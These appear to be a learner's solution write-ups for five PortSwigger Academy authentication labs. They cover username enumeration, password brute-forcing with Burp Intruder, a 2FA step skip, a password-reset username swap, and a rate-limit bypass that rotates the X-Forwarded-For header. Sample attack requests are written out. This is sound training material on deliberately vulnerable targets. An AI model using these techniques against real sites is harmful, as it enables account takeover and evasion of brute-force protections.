
# Lab 1

## Description

This lab is vulnerable to username enumeration and password brute-force attacks. It has an account with a predictable username and password, which can be found in the following wordlists:

- [Candidate usernames](https://portswigger.net/web-security/authentication/auth-lab-usernames)
- [Candidate passwords](https://portswigger.net/web-security/authentication/auth-lab-passwords)

To solve the lab, enumerate a valid username, brute-force this user's password, then access their account page.


## Solution

Use burp intruder with the the login POST request. Enumerating username first yields `alerts` as username. Rerun the bruteforce with the password list which returns `biteme`.  Logging in as user `alerts` solve the lab.

Hydra could be used here for faster bruteforcing, but the list is short enough for burp community to be enough.

# Lab 2

## Description

This lab's two-factor authentication can be bypassed. You have already obtained a valid username and password, but do not have access to the user's 2FA verification code. To solve the lab, access Carlos's account page.

- Your credentials: `wiener:peter`
- Victim's credentials `carlos:montoya`


## Solution

Login with the attacker credentials shows the login process:

- /login : asking for username:password
- /login2 : asking for security code

However, when completing the first login page (using  credentials), the account login is already validated  - the server returns a valid session cookie that can be used to access `/my-account` page directly without needing the verification code.


# Lab 3

## Description

This lab's password reset functionality is vulnerable. To solve the lab, reset Carlos's password then log in and access his "My account" page.

- Your credentials: `wiener:peter`
- Victim's username: `carlos`

## Solution

Completing the password reset process with `wiener` user with following steps:

- /forgot-password
- enter the username
- receive reset password link
- follow the link
- change the password

Looking at the request changing the password shows:

```
POST /forgot-password?temp-forgot-password-token=ayasj1i6wgd3cdamrsmdz8d1ruw7cwls HTTP/2
Host: 0a7900fd044cc36180635376002f00a5.web-security-academy.net
[...]
temp-forgot-password-token=ayasj1i6wgd3cdamrsmdz8d1ruw7cwls&username=wiener&new-password-1=test&new-password-2=test
```

The username is send with the reset request. Changing it to value `carlos`:

```
POST /forgot-password?temp-forgot-password-token=ayasj1i6wgd3cdamrsmdz8d1ruw7cwls HTTP/2
Host: 0a7900fd044cc36180635376002f00a5.web-security-academy.net
[...]
temp-forgot-password-token=ayasj1i6wgd3cdamrsmdz8d1ruw7cwls&username=carlos&new-password-1=test&new-password-2=test
```

changes the password to `test` and enables the attacker to login as `carlos` user and solve the lab.


# Lab 4

## Description

This lab is subtly vulnerable to username enumeration and password brute-force attacks. It has an account with a predictable username and password, which can be found in the following wordlists:

- [Candidate usernames](https://portswigger.net/web-security/authentication/auth-lab-usernames)
- [Candidate passwords](https://portswigger.net/web-security/authentication/auth-lab-passwords)

To solve the lab, enumerate a valid username, brute-force this user's password, then access their account page.

## Solution

Heading to the login page and using credentials:

```
test:test
```

returns:

```
[...]
<p class=is-warning>Invalid username or password </p>
[...]
```

Download the username and password lists, locate the login request to send it to intruder. Then map the payload area to `username`, populate the payload list with the username list. Finally heading to intruder settings and scroll down to `Grep - Extract`, click add and select `Invalid username or password` in the response. Now run the attack and watch closely for a difference. I didn't get it right away because I used `test:test` credentials which is a valid username. The difference is subbtle:

valid username:

```
[...]
<p class=is-warning>Invalid username or password </p>
[...]
```

invalid username:

```
[...]
<p class=is-warning>Invalid username or password.</p>
[...]
```

**Note:** After retesting (relaunching test instance) it turns out the username and password are picked randomly from the two lists given for this lab. This means I just had bad luck with the first credentials I used for testing.  


# Lab 5

## Description

This lab is vulnerable to username enumeration using its response times. To solve the lab, enumerate a valid username, brute-force this user's password, then access their account page.

- Your credentials: `wiener:peter`
- [Candidate usernames](https://portswigger.net/web-security/authentication/auth-lab-usernames)
- [Candidate passwords](https://portswigger.net/web-security/authentication/auth-lab-passwords)

## Solution

First I need a baseline comparison of a valid username vs invalid username:

```
username=wiener&password=test
[...]
250 millis
```

vs

```
username=test&password=test
[...]
223 millis
```

The difference isn't big but it's a start. The question is, why does the server take longer to respond ?

```
username=test&password=test0a3c00bd0332a6ca809a35f900bb00c60a3c00bd0332a6ca809a35f900bb00c6
[...]
224 millis
```


```
username=wiener&password=test0a3c00bd0332a6ca809a35f900bb00c60a3c00bd0332a6ca809a35f900bb00c6
[...]
223 millis
```

These results were strange until I looked at the page render:

```
[...]
<p class=is-warning>You have made too many incorrect login attempts. Please try again in 30 minute(s).</p>
[...]
```

Trying with a different cookie shows the same result, which means this isn't a session blockage. If it doesn't block on session it probably blocks on IP. Using hearders like this:

```
POST /login HTTP/2
[...]
X-Forwarded-For: localhost

username=wiener&password=test0a3c00bd0332aer6ca809a35f900bb00c60a3c00bd0332a6ca809a35f900bb00c6
```

returns:

```
HTTP/2 200 OK
[...]
Invalid username or password.
[...]
543 millis
```

The bypass with X-forwarded header works and the delay is longer using a valid username with a long password. This means the server checks the username, if it exists it checks the password, if it doesn't it responds right away. 

I can now use the username list given above in burp intruder. In order to bypass the IP blockage I need to use a different IP or value for the X-forwarded header. In this instance it works to just use ``
`Pitchwork attack` and reuse the same username list for both values:

```
POST /login HTTP/2
[...]
X-Forwarded-For: §wiener§

username=§wiener§&password=test0a3c00bd0332aer6ca809a35f900bb00c60a3c00bd0332a6ca809a35f900bb00c6
```

Once the attack finishes, results can be filtered using response time which results in:

```
alerts   581
wiener   535
```

Which means `alerts` is a valid username.

Using the same method to bruteforce the password using the password list:

```
POST /login HTTP/2
[...]
X-Forwarded-For: §127.0.0.1§

username=alerts&password=§test§
```

one result stands out on response type:

```
jessica   302
```

which is a redirect to the account page and solves the lab.



Now that we have a valid username, the password attack is just running intruder with the payload field mapped to `password` and using the password file. This part is straight forward because on correct credentials the page returns 302 instead of 200.

In possession of both the username and password of the account we can log in and solve the lab.
